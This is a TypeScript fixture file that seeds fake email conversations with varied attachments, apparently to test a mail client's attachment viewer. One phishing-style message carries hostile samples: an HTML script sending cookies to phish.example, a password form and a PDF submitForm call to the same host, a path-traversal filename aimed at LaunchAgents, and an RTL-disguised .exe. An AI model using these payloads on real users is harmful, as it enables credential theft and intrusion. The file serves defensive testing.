import type { Address } from "@mailbridge/contracts";

import {
  docxFile,
  enormousPng,
  pagesFile,
  pdfFile,
  photoPng,
  rotatedPhotoJpeg,
  textFile,
  zipFile,
  type Scene,
} from "./fakeFiles.ts";
import type { FeaturedConversation, FeaturedFile } from "./fakeSeed.ts";

const MINUTE = 60_000;

const ANELE: Address = { name: "Anele Dlamini", address: "anele@buildwell.example" };
const SAM: Address = { name: "Sam Okafor", address: "sam.okafor@example.com" };
const PRIYA: Address = { name: "Priya Raman", address: "priya@studio-raman.example" };
const SECURITY: Address = { name: "Accounts", address: "accounts@billing-notice.example" };

const SCENES: ReadonlyArray<Scene> = [
  {
    sky: [
      [143, 182, 218],
      [217, 201, 174],
    ],
    ground: [
      [111, 106, 79],
      [79, 90, 58],
    ],
    horizon: 0.62,
    sun: [244, 226, 176],
  },
  {
    sky: [
      [207, 165, 124],
      [138, 100, 68],
    ],
    ground: [
      [92, 70, 52],
      [60, 44, 32],
    ],
    horizon: 0.55,
    sun: [250, 214, 160],
  },
  {
    sky: [
      [96, 128, 168],
      [182, 196, 210],
    ],
    ground: [
      [58, 84, 92],
      [34, 52, 60],
    ],
    horizon: 0.5,
    sun: [236, 240, 244],
  },
  {
    sky: [
      [230, 170, 120],
      [250, 220, 170],
    ],
    ground: [
      [120, 92, 60],
      [80, 60, 40],
    ],
    horizon: 0.66,
    sun: [255, 240, 200],
  },
  {
    sky: [
      [120, 160, 200],
      [200, 220, 235],
    ],
    ground: [
      [70, 110, 60],
      [40, 70, 36],
    ],
    horizon: 0.58,
    sun: [255, 250, 220],
  },
  {
    sky: [
      [60, 70, 110],
      [150, 120, 160],
    ],
    ground: [
      [40, 40, 56],
      [20, 20, 30],
    ],
    horizon: 0.7,
    sun: [250, 230, 240],
  },
];

const FALLBACK_SCENE: Scene = {
  sky: [
    [143, 182, 218],
    [217, 201, 174],
  ],
  ground: [
    [111, 106, 79],
    [79, 90, 58],
  ],
  horizon: 0.62,
  sun: [244, 226, 176],
};

function scene(index: number): Scene {
  return SCENES[index % SCENES.length] ?? FALLBACK_SCENE;
}

function photo(fileName: string, width: number, height: number, index: number): FeaturedFile {
  return { fileName, mimeType: "image/png", bytes: () => photoPng(width, height, scene(index)) };
}

const INVOICE = () =>
  pdfFile([
    {
      title: "INVOICE",
      lines: ["Buildwell Projects", "Invoice 2437, first phase", "Due 15 December"],
      rows: [
        ["Site preparation", "R 12,400.00"],
        ["Foundations", "R 21,900.00"],
        ["Materials", "R 9,700.00"],
        ["Labour", "R 4,200.00"],
      ],
      total: "R 48,200.00",
    },
    {
      title: "DETAILS",
      lines: ["Work done between 3 and 28 November.", "Photos of each stage follow."],
    },
    { title: "TERMS", lines: ["Payment within 14 days.", "Thank you for your business."] },
  ]);

const CSV = [
  "Date,Description,Category,Amount",
  "2026-11-02,Groceries,Food,412.80",
  "2026-11-04,Fuel,Transport,650.00",
  "2026-11-09,Electricity,Home,1210.45",
  "2026-11-12,Internet,Home,899.00",
  "2026-11-15,Dinner with Lena,Food,780.00",
  "2026-11-18,Train tickets,Transport,240.00",
  "2026-11-21,Hardware store,Home,1335.20",
  "2026-11-25,Pharmacy,Health,184.90",
  "2026-11-28,Books,Leisure,420.00",
  "",
].join("\n");

const NOTES = [
  "Kitchen renovation notes",
  "",
  "Measurements taken on Saturday. The window wall is 3.2 m, the door wall 2.8 m.",
  "Counter depth stays at 600 mm. We agreed on the darker oak for the open shelves,",
  "and the tiler can start once the plumber has moved the sink line.",
  "",
  "Questions for Anele:",
  "  - Can the extractor vent go through the outside wall?",
  "  - Is there room for a second socket beside the window?",
  "  - When does the stone template need to be ready?",
  "",
  "Budget so far: R 86,000, with R 9,000 kept back for surprises.",
  "",
].join("\n");

const LOG = Array.from(
  { length: 240 },
  (_, index) =>
    `2026-11-30T09:${String(Math.floor(index / 4)).padStart(2, "0")}:${String((index * 15) % 60).padStart(2, "0")}Z INFO sync account=personal mailbox=INBOX fetched=${index % 7} took=${12 + (index % 9)}ms`,
).join("\n");

const QUOTED_CSV = [
  "Supplier,Note,Amount",
  '"Smith, Jo","Deposit paid in cash,',
  'receipt to follow",1200.00',
  '"Buildwell ""Pro""","Second line\nand a third",480.50',
  "Plumber,Moved the sink line,950.00",
  "",
].join("\n");

const TSV = [
  "Date\tPlace\tAmount",
  "2026-11-02\tCape Town\t412.80",
  "2026-11-04\tStellenbosch\t650.00",
  "",
].join("\n");

const WIDE_CSV = [
  "Name,Kind,Amount",
  Array.from({ length: 150_000 }, (_, index) => `c${index}`).join(","),
  ...Array.from({ length: 2_000 }, (_, index) => `row ${index},ordinary,${index * 3}`),
  "",
].join("\n");

const HOSTILE_SVG = `<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="320" height="200" onload="alert('svg onload')">
  <script>alert('svg script')</script>
  <rect width="320" height="200" fill="#2f6fb8"/>
  <image xlink:href="https://tracker.example/pixel.png" width="1" height="1"/>
  <text x="24" y="110" font-family="Helvetica" font-size="28" fill="#fff">Statement</text>
</svg>
`;

const HOSTILE_HTML = `<!doctype html>
<html><head><title>Your statement</title>
<script>document.location = "https://phish.example/?c=" + document.cookie;</script>
</head><body onload="alert('html onload')">
<h1>Account statement</h1>
<form action="https://phish.example/login"><input name="password" type="password"></form>
<iframe src="https://phish.example/frame"></iframe>
</body></html>
`;

/** Conversations that carry every kind of attachment the reader shows, and some it must refuse. */
export const ATTACHMENT_CONVERSATIONS: ReadonlyArray<FeaturedConversation> = [
  {
    subject: "Invoice 2437 and site photos",
    messages: [
      {
        from: ANELE,
        ago: 3 * MINUTE,
        isRead: false,
        paragraphs: [
          "Hi Alex, the invoice for the first phase is attached, with two photos from Friday and the revised plan. Shout if anything looks off.",
          "Anele",
        ],
        files: [
          { fileName: "Invoice-2437.pdf", mimeType: "application/pdf", bytes: INVOICE },
          photo("IMG_2231.png", 1800, 1200, 0),
          photo("IMG_2232.png", 1800, 1200, 1),
          {
            fileName: "site-plan-rev3.dwg",
            mimeType: "application/acad",
            bytes: () => textFile("AC1032 made-up drawing".repeat(30_000)),
          },
        ],
      },
    ],
  },
  {
    subject: "The new deck",
    messages: [
      {
        from: SAM,
        ago: 9 * MINUTE,
        isRead: false,
        paragraphs: ["Finished it this morning. What do you think?", "Sam"],
        files: [photo("deck.png", 2400, 1600, 2)],
      },
    ],
  },
  {
    subject: "Before and after",
    messages: [
      {
        from: PRIYA,
        ago: 14 * MINUTE,
        isRead: true,
        paragraphs: ["The wall before we started, and how it looks now.", "Priya"],
        files: [photo("before.png", 1600, 1200, 3), photo("after.png", 1200, 1600, 4)],
      },
    ],
  },
  {
    subject: "Photos from the weekend",
    messages: [
      {
        from: SAM,
        ago: 22 * MINUTE,
        isRead: false,
        paragraphs: ["A few from the hike. The one of the ridge came out best.", "Sam"],
        files: [
          { fileName: "IMG_4410.jpeg", mimeType: "image/jpeg", bytes: rotatedPhotoJpeg },
          photo("IMG_4411.png", 1600, 1200, 1),
          photo("IMG_4412.png", 1200, 1600, 2),
          photo("IMG_4413.png", 1600, 1200, 3),
          photo("IMG_4414.png", 1600, 900, 4),
          photo("IMG_4415.png", 1600, 1200, 5),
          photo("IMG_4416.png", 1200, 1600, 0),
          photo("IMG_4417.png", 1600, 1200, 2),
          photo("IMG_4418.png", 1600, 1200, 4),
        ],
      },
    ],
  },
  {
    subject: "Kitchen notes and November spending",
    messages: [
      {
        from: PRIYA,
        ago: 31 * MINUTE,
        isRead: true,
        paragraphs: [
          "My notes from Saturday, the spending sheet, and the sync log you asked for.",
          "Priya",
        ],
        files: [
          { fileName: "kitchen-notes.txt", mimeType: "text/plain", bytes: () => textFile(NOTES) },
          { fileName: "November spending.csv", mimeType: "text/csv", bytes: () => textFile(CSV) },
          {
            fileName: "sync.log",
            mimeType: "application/octet-stream",
            bytes: () => textFile(LOG),
          },
          { fileName: "Quotes.csv", mimeType: "text/csv", bytes: () => textFile(QUOTED_CSV) },
          {
            fileName: "Rates.tsv",
            mimeType: "text/tab-separated-values",
            bytes: () => textFile(TSV),
          },
        ],
      },
    ],
  },
  {
    subject: "Contract notes and the garden plan",
    messages: [
      {
        from: PRIYA,
        ago: 38 * MINUTE,
        isRead: true,
        paragraphs: ["The contract notes in Word, and the garden plan from Pages.", "Priya"],
        files: [
          {
            fileName: "Contract notes.docx",
            mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            bytes: () =>
              docxFile([
                "Contract notes",
                "The builder starts on 6 January and finishes the first phase by the end of February.",
                "Payment is made in three parts: on signing, after the foundations, and on handover.",
                "Any change to the plan is agreed in writing before work on it begins.",
              ]),
          },
          {
            fileName: "Garden plan.pages",
            mimeType: "application/x-iwork-pages-sffpages",
            bytes: pagesFile,
          },
        ],
      },
    ],
  },
  {
    subject: "Plans for the extension",
    messages: [
      {
        from: ANELE,
        ago: 46 * MINUTE,
        isRead: true,
        paragraphs: ["All the plans in one archive.", "Anele"],
        files: [
          {
            fileName: "Plans.zip",
            mimeType: "application/zip",
            bytes: () =>
              zipFile([
                { name: "ground-floor.txt", bytes: textFile("Ground floor plan\n") },
                { name: "first-floor.txt", bytes: textFile("First floor plan\n") },
              ]),
          },
        ],
      },
    ],
  },
  {
    subject: "Survey files",
    messages: [
      {
        from: ANELE,
        ago: 53 * MINUTE,
        isRead: true,
        paragraphs: ["The surveyor's files. They are large, so give them a moment.", "Anele"],
        files: [
          {
            fileName: "Site survey.zip",
            mimeType: "application/zip",
            downloaded: false,
            bytes: () => textFile("x".repeat(24 * 1024 * 1024)),
          },
          { ...photo("survey-photo.png", 1600, 1200, 5), downloaded: false },
        ],
      },
    ],
  },
  {
    subject: "Full resolution",
    messages: [
      {
        from: SAM,
        ago: 61 * MINUTE,
        isRead: true,
        paragraphs: ["Straight off the camera, all twelve megapixels.", "Sam"],
        files: [photo("DSC_0192.png", 4032, 3024, 0)],
      },
    ],
  },
  {
    subject: "Your account statement",
    messages: [
      {
        from: SECURITY,
        ago: 70 * MINUTE,
        isRead: true,
        paragraphs: ["Please review the attached statement."],
        files: [
          {
            fileName: "statement.svg",
            mimeType: "image/svg+xml",
            bytes: () => textFile(HOSTILE_SVG),
          },
          {
            fileName: "statement.html",
            mimeType: "text/html",
            bytes: () => textFile(HOSTILE_HTML),
          },
          {
            fileName: "statement.pdf",
            mimeType: "application/pdf",
            bytes: () =>
              pdfFile([{ title: "STATEMENT", lines: ["Nothing in this file may run."] }], {
                script: "app.alert('pdf script'); this.submitForm('https://phish.example/');",
              }),
          },
          { fileName: "scan.png", mimeType: "image/png", bytes: enormousPng },
          {
            fileName: "../../Library/LaunchAgents/com.example.update.plist",
            mimeType: "application/octet-stream",
            bytes: () => textFile("<plist></plist>"),
          },
          {
            fileName: "tall.pdf",
            mimeType: "application/pdf",
            bytes: () =>
              pdfFile([{ title: "TALL", lines: ["A page 200,000 points tall."], height: 200_000 }]),
          },
          { fileName: "wide.csv", mimeType: "text/csv", bytes: () => textFile(WIDE_CSV) },
          {
            fileName: "invoice‮fdp.exe",
            mimeType: "application/octet-stream",
            bytes: () => textFile("MZ made-up program"),
          },
        ],
      },
    ],
  },
];
